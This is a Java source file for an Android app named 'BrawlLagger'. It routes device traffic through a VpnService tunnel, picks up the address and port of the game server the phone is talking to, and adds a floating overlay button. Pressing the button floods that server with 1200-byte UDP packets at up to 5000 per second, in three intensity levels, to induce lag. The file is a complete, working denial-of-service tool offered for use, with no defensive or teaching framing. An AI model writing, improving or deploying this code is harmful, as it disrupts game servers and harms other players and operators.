package com.venice.lagger;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.content.Intent;
import android.graphics.Color;
import android.graphics.PixelFormat;
import android.graphics.drawable.GradientDrawable;
import android.net.ConnectivityManager;
import android.net.Network;
import android.net.NetworkCapabilities;
import android.net.VpnService;
import android.os.Handler;
import android.os.Looper;
import android.os.ParcelFileDescriptor;
import android.view.Gravity;
import android.view.MotionEvent;
import android.view.View;
import android.view.WindowManager;
import android.widget.TextView;

import java.io.FileInputStream;
import java.io.FileOutputStream;
import java.io.InputStream;
import java.net.DatagramPacket;
import java.net.DatagramSocket;
import java.net.InetAddress;
import java.net.InetSocketAddress;
import java.net.Socket;
import java.util.Arrays;
import java.util.Map;
import java.util.concurrent.ConcurrentHashMap;

public class OverlayService extends VpnService {
    private final Handler main = new Handler(Looper.getMainLooper());
    private final Object wlock = new Object();
    private final Map<String, DatagramSocket> socks = new ConcurrentHashMap<>();
    private final Map<String, Flow> flows = new ConcurrentHashMap<>();
    private WindowManager wm;
    private TextView fab;
    private WindowManager.LayoutParams lp;
    private ParcelFileDescriptor tun;
    private FileOutputStream tout;
    private volatile boolean running = false;
    private volatile boolean up = false;
    private volatile long lastSeen = 0;
    private volatile int seen = 0;
    private volatile int got = 0;
    private String ip;
    private int port;
    private int level = 0;
    private static final String[] NAMES = {"SOFT", "MED", "HARD"};
    private static final int[] PPS = {1000, 2500, 5000};
    private static final int ON_MS = 250;
    private static final int OFF_MS = 750;

    static class Flow {
        Socket s;
        long seq;
        long ack;
    }

    @Override public int onStartCommand(Intent i, int f, int s) {
        NotificationManager nm = getSystemService(NotificationManager.class);
        nm.createNotificationChannel(new NotificationChannel("lag", "Lagger", NotificationManager.IMPORTANCE_LOW));
        Notification n = new Notification.Builder(this, "lag")
                .setContentTitle("BrawlLagger")
                .setContentText("In ascolto sul tunnel")
                .setSmallIcon(android.R.drawable.sym_def_app_icon)
                .build();
        startForeground(1, n);
        show();
        startTun();
        return START_STICKY;
    }

    private boolean out(Object s) {
        try {
            if (s instanceof DatagramSocket) {
                if (protect((DatagramSocket) s)) return true;
            } else {
                if (protect((Socket) s)) return true;
            }
        } catch (Exception e) { }
        try {
            ConnectivityManager cm = getSystemService(ConnectivityManager.class);
            for (Network n : cm.getAllNetworks()) {
                NetworkCapabilities c = cm.getNetworkCapabilities(n);
                if (c != null && c.hasCapability(NetworkCapabilities.NET_CAPABILITY_NOT_VPN)
                        && c.hasCapability(NetworkCapabilities.NET_CAPABILITY_INTERNET)) {
                    if (s instanceof DatagramSocket) n.bindSocket((DatagramSocket) s);
                    else n.bindSocket((Socket) s);
                    return true;
                }
            }
        } catch (Exception e) { }
        return false;
    }

    private void startTun() {
        if (up) return;
        try {
            Builder b = new Builder();
            b.setSession("BrawlLagger");
            b.addAddress("10.8.0.2", 32);
            b.addRoute("0.0.0.0", 0);
            b.addDnsServer("1.1.1.1");
            b.addDnsServer("8.8.8.8");
            b.addDisallowedApplication(getPackageName());
            b.setMtu(1500);
            b.setBlocking(true);
            tun = b.establish();
            if (tun == null) { label("VPN KO"); return; }
            FileInputStream in = new FileInputStream(tun.getFileDescriptor());
            tout = new FileOutputStream(tun.getFileDescriptor());
            up = true;
            label("LAG");
            new Thread(() -> loop(in)).start();
        } catch (Exception e) { label("VPN KO"); }
    }

    private void loop(FileInputStream in) {
        byte[] buf = new byte[32767];
        while (up) {
            int len;
            try { len = in.read(buf); } catch (Exception e) { break; }
            if (len < 28) continue;
            if (((buf[0] >> 4) & 0xF) != 4) continue;
            int ihl = (buf[0] & 0xF) * 4;
            seen++;
            if (seen % 5 == 0) label("U" + seen + " R" + got);
            int proto = buf[9];
            if (proto == 17) udp(buf, len, ihl);
            else if (proto == 6) tcp(buf, len, ihl);
        }
    }

    private void udp(byte[] b, int len, int ihl) {
        if (len < ihl + 8) return;
        int sp = u16(b, ihl);
        int dp = u16(b, ihl + 2);
        String sip = ip4(b, 12);
        String dip = ip4(b, 16);
        int pl = len - ihl - 8;
        if (pl <= 0) return;
        if (dp != 53) { ip = dip; port = dp; lastSeen = System.currentTimeMillis(); }
        byte[] data = Arrays.copyOfRange(b, ihl + 8, len);
        String key = dip + ":" + dp;
        DatagramSocket ds = socks.get(key);
        if (ds == null) {
            try {
                DatagramSocket n = new DatagramSocket();
                out(n);
                socks.put(key, n);
                ds = n;
                final DatagramSocket fs = n;
                final String a = sip, c = dip;
                final int p1 = sp, p2 = dp;
                new Thread(() -> reader(fs, a, p1, c, p2)).start();
            } catch (Exception e) { return; }
        }
        try {
            ds.send(new DatagramPacket(data, data.length, InetAddress.getByName(dip), dp));
        } catch (Exception e) { }
    }

    private void reader(DatagramSocket ds, String gip, int gp, String sip, int sp) {
        byte[] r = new byte[32767];
        DatagramPacket p = new DatagramPacket(r, r.length);
        while (up) {
            try { ds.receive(p); } catch (Exception e) { return; }
            got++;
            label("U" + seen + " R" + got);
            udpReply(sip, sp, gip, gp, Arrays.copyOf(r, p.getLength()));
        }
    }

    private void tcp(byte[] b, int len, int ihl) {
        if (len < ihl + 20) return;
        int sp = u16(b, ihl);
        int dp = u16(b, ihl + 2);
        long cseq = u32(b, ihl + 4);
        int flags = b[ihl + 13] & 0xFF;
        int thl = ((b[ihl + 12] & 0xF0) >> 4) * 4;
        String sip = ip4(b, 12);
        String dip = ip4(b, 16);
        int pl = len - ihl - thl;
        String key = sip + ":" + sp + ">" + dip + ":" + dp;
        Flow f = flows.get(key);

        if ((flags & 0x02) != 0 && f == null) {
            Flow nf = new Flow();
            nf.seq = 100000L + (long) (Math.random() * 900000000L);
            nf.ack = cseq + 1;
            flows.put(key, nf);
            final String a = sip, c = dip;
            final int p1 = sp, p2 = dp;
            new Thread(() -> {
                try {
                    Socket s = new Socket();
                    out(s);
                    s.connect(new InetSocketAddress(c, p2), 6000);
                    nf.s = s;
                    writeTcp(c, p2, a, p1, nf.seq, nf.ack, 0x12, null);
                    nf.seq++;
                    InputStream is = s.getInputStream();
                    byte[] r = new byte[16384];
                    int n;
                    while ((n = is.read(r)) > 0) {
                        got++;
                        writeTcp(c, p2, a, p1, nf.seq, nf.ack, 0x18, Arrays.copyOf(r, n));
                        nf.seq += n;
                    }
                    writeTcp(c, p2, a, p1, nf.seq, nf.ack, 0x11, null);
                    flows.remove(key);
                } catch (Exception e) {
                    writeTcp(c, p2, a, p1, nf.seq, nf.ack, 0x14, null);
                    flows.remove(key);
                }
            }).start();
            return;
        }
        if (f == null) return;
        if (pl > 0 && f.s != null) {
            try { f.s.getOutputStream().write(b, ihl + thl, pl); } catch (Exception e) { }
            f.ack = cseq + pl;
            writeTcp(dip, dp, sip, sp, f.seq, f.ack, 0x10, null);
        }
        if ((flags & 0x01) != 0 && f.s != null) {
            try { f.s.close(); } catch (Exception e) { }
            flows.remove(key);
        }
    }

    private void writeTcp(String sip, int sp, String dip, int dp, long seq, long ack, int flags, byte[] data) {
        int dl = data == null ? 0 : data.length;
        byte[] pkt = new byte[40 + dl];
        pkt[0] = 0x45;
        pkt[2] = (byte) ((pkt.length >> 8) & 0xFF);
        pkt[3] = (byte) (pkt.length & 0xFF);
        pkt[8] = 64;
        pkt[9] = 6;
        putIp(pkt, 12, sip);
        putIp(pkt, 16, dip);
        int ck = csum(pkt, 20);
        pkt[10] = (byte) ((ck >> 8) & 0xFF);
        pkt[11] = (byte) (ck & 0xFF);
        int t = 20;
        pkt[t] = (byte) ((sp >> 8) & 0xFF);
        pkt[t + 1] = (byte) (sp & 0xFF);
        pkt[t + 2] = (byte) ((dp >> 8) & 0xFF);
        pkt[t + 3] = (byte) (dp & 0xFF);
        putU32(pkt, t + 4, seq);
        putU32(pkt, t + 8, ack);
        pkt[t + 12] = (byte) 0x50;
        pkt[t + 13] = (byte) flags;
        pkt[t + 14] = (byte) 0xFF;
        pkt[t + 15] = (byte) 0xFF;
        if (dl > 0) System.arraycopy(data, 0, pkt, 40, dl);
        int tc = tcpCsum(pkt, 20, 20 + dl);
        pkt[t + 16] = (byte) ((tc >> 8) & 0xFF);
        pkt[t + 17] = (byte) (tc & 0xFF);
        synchronized (wlock) {
            try { tout.write(pkt); } catch (Exception e) { }
        }
    }

    private void udpReply(String sip, int sp, String dip, int dp, byte[] data) {
        byte[] pkt = new byte[28 + data.length];
        pkt[0] = 0x45;
        pkt[2] = (byte) ((pkt.length >> 8) & 0xFF);
        pkt[3] = (byte) (pkt.length & 0xFF);
        pkt[8] = 64;
        pkt[9] = 17;
        putIp(pkt, 12, sip);
        putIp(pkt, 16, dip);
        int ck = csum(pkt, 20);
        pkt[10] = (byte) ((ck >> 8) & 0xFF);
        pkt[11] = (byte) (ck & 0xFF);
        pkt[20] = (byte) ((sp >> 8) & 0xFF);
        pkt[21] = (byte) (sp & 0xFF);
        pkt[22] = (byte) ((dp >> 8) & 0xFF);
        pkt[23] = (byte) (dp & 0xFF);
        int ul = 8 + data.length;
        pkt[24] = (byte) ((ul >> 8) & 0xFF);
        pkt[25] = (byte) (ul & 0xFF);
        System.arraycopy(data, 0, pkt, 28, data.length);
        synchronized (wlock) {
            try { tout.write(pkt); } catch (Exception e) { }
        }
    }

    private static int u16(byte[] b, int o) { return ((b[o] & 0xFF) << 8) | (b[o + 1] & 0xFF); }

    private static long u32(byte[] b, int o) {
        return ((long) (b[o] & 0xFF) << 24) | ((b[o + 1] & 0xFF) << 16) | ((b[o + 2] & 0xFF) << 8) | (b[o + 3] & 0xFF);
    }

    private static void putU32(byte[] b, int o, long v) {
        b[o] = (byte) ((v >> 24) & 0xFF);
        b[o + 1] = (byte) ((v >> 16) & 0xFF);
        b[o + 2] = (byte) ((v >> 8) & 0xFF);
        b[o + 3] = (byte) (v & 0xFF);
    }

    private static String ip4(byte[] b, int o) {
        return (b[o] & 0xFF) + "." + (b[o + 1] & 0xFF) + "." + (b[o + 2] & 0xFF) + "." + (b[o + 3] & 0xFF);
    }

    private static void putIp(byte[] b, int o, String s) {
        String[] p = s.split("\\.");
        for (int i = 0; i < 4; i++) b[o + i] = (byte) Integer.parseInt(p[i]);
    }

    private static int csum(byte[] b, int len) {
        long sum = 0;
        for (int i = 0; i < len; i += 2) sum += u16(b, i);
        while ((sum >> 16) != 0) sum = (sum & 0xFFFF) + (sum >> 16);
        return (int) (~sum & 0xFFFF);
    }

    private static int tcpCsum(byte[] pkt, int off, int len) {
        long sum = 0;
        for (int i = 12; i < 20; i += 2) sum += u16(pkt, i);
        sum += 6;
        sum += len;
        for (int i = off; i < off + len; i += 2) {
            int hi = pkt[i] & 0xFF;
            int lo = (i + 1 < off + len) ? (pkt[i + 1] & 0xFF) : 0;
            sum += (hi << 8) | lo;
        }
        while ((sum >> 16) != 0) sum = (sum & 0xFFFF) + (sum >> 16);
        return (int) (~sum & 0xFFFF);
    }

    private void show() {
        wm = (WindowManager) getSystemService(WINDOW_SERVICE);
        fab = new TextView(this);
        fab.setTextColor(Color.WHITE);
        fab.setTextSize(15f);
        fab.setGravity(Gravity.CENTER);
        paint("#8E24AA");
        label("...");

        lp = new WindowManager.LayoutParams(190, 190,
                WindowManager.LayoutParams.TYPE_APPLICATION_OVERLAY,
                WindowManager.LayoutParams.FLAG_NOT_FOCUSABLE, PixelFormat.TRANSLUCENT);
        lp.gravity = Gravity.TOP | Gravity.START;
        lp.x = 30;
        lp.y = 350;

        fab.setOnTouchListener(new View.OnTouchListener() {
            float dx, dy; int sx, sy; long t0; boolean moved;
            @Override public boolean onTouch(View v, MotionEvent e) {
                switch (e.getActionMasked()) {
                    case MotionEvent.ACTION_DOWN:
                        dx = lp.x - e.getRawX(); dy = lp.y - e.getRawY();
                        sx = lp.x; sy = lp.y; t0 = System.currentTimeMillis(); moved = false;
                        return true;
                    case MotionEvent.ACTION_MOVE:
                        lp.x = (int) (e.getRawX() + dx);
                        lp.y = (int) (e.getRawY() + dy);
                        if (Math.abs(lp.x - sx) > 20 || Math.abs(lp.y - sy) > 20) moved = true;
                        wm.updateViewLayout(fab, lp);
                        return true;
                    case MotionEvent.ACTION_UP:
                        if (!moved) {
                            if (System.currentTimeMillis() - t0 >= 600) cycle();
                            else toggle();
                        }
                        return true;
                }
                return false;
            }
        });
        wm.addView(fab, lp);
    }

    private void label(final String t) { main.post(() -> fab.setText(t)); }

    private void paint(final String color) {
        main.post(() -> {
            GradientDrawable bg = new GradientDrawable();
            bg.setColor(Color.parseColor(color));
            bg.setCornerRadius(95f);
            bg.setStroke(6, Color.WHITE);
            fab.setBackground(bg);
        });
    }

    private void cycle() {
        level = (level + 1) % NAMES.length;
        label(running ? NAMES[level] : "LAG\n" + NAMES[level]);
    }

    private void toggle() {
        if (running) { stop("LAG\n" + NAMES[level]); return; }
        if (!up) { label("VPN KO"); return; }
        if (ip == null) { label("NO\nSRV"); return; }
        running = true;
        paint("#C62828");
        label(NAMES[level]);
        new Thread(this::flood).start();
        new Thread(this::watch).start();
    }

    private void stop(String t) {
        running = false;
        paint("#8E24AA");
        label(t);
    }

    private void watch() {
        while (running) {
            try { Thread.sleep(1000); } catch (InterruptedException e) { return; }
            if (System.currentTimeMillis() - lastSeen > 20000) stop("FINE");
        }
    }

    private void flood() {
        try {
            DatagramSocket ds = new DatagramSocket();
            out(ds);
            InetAddress a = InetAddress.getByName(ip);
            byte[] p = new byte[1200];
            while (running) {
                int n = Math.max(20, PPS[level] * ON_MS / 1000);
                long per = (long) (ON_MS * 1_000_000L / n);
                for (int i = 0; i < n && running; i++) {
                    ds.send(new DatagramPacket(p, p.length, a, port));
                    long t = System.nanoTime() + per;
                    while (System.nanoTime() < t) { }
                }
                Thread.sleep(OFF_MS);
            }
            ds.close();
        } catch (Exception e) {
            running = false;
            paint("#8E24AA");
        }
    }

    @Override public void onRevoke() {
        up = false;
        running = false;
        super.onRevoke();
    }

    @Override public void onDestroy() {
        up = false;
        running = false;
        if (wm != null && fab != null) wm.removeView(fab);
        try { if (tun != null) tun.close(); } catch (Exception e) { }
        super.onDestroy();
    }
}
